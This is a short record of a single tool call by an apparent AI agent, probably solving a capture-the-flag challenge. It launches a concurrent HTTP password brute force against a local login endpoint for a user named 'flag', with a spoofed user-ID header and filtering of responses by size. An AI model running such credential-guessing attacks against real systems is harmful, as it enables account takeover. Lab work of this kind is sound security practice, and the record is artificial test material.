# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用brute工具对flag用户执行HTTP密码爆破

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 通过响应差异识别正确密码","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32784","body":"username=flag\u0026user_id=10052\u0026password={{PATH}}","concurrent":5,"exclude-size":"239","headers":"X-UserId: 10052\nContent-Type: application/x-www-form-urlencoded","method":"POST","paths":"/password/flag","redirect-times":0,"timeout":10},"human_readable_thought":"使用brute工具对flag用户执行HTTP密码爆破","identifier":"brute_flag_password","next_movements":[{"id":"systematic_password_brute","op":"doing"}]}
```

